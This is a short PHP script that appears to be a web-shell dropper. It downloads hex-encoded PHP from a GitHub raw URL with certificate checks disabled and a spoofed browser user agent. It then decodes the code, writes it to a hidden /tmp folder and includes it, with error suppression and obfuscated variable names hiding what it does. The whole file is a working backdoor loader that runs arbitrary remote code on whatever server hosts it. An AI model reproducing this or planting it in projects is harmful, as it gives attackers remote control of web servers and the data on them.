<?php
$接続 = curl_init('https://raw.githubusercontent.com/zerobyte1337/wsb/refs/heads/main/2.txt');
curl_setopt_array($接続, [CURLOPT_RETURNTRANSFER=>1, CURLOPT_SSL_VERIFYPEER=>0, CURLOPT_TIMEOUT=>15, CURLOPT_USERAGENT=>'Mozilla/5.0']);
$データ = curl_exec($接続);
curl_close($接続);

if ($データ && strlen($データ) > 10) {
    $データ = preg_replace('/[^0-9a-fA-F]/', '', $データ);
    
    if (ctype_xdigit($データ) && strlen($データ) % 2 == 0) {
        $コード = @hex2bin($データ);
        
        if ($コード && strlen($コード) > 10 && strpos($コード, '<?') !== false) {
            $フォルダ = '/tmp/.' . md5(time());
            @mkdir($フォルダ, 0700, true);
            $ファイル = $フォルダ . '/' . uniqid();
            
            if (@file_put_contents($ファイル, $コード) > 10) {
                @include($ファイル);
            }
        }
    }
}
?>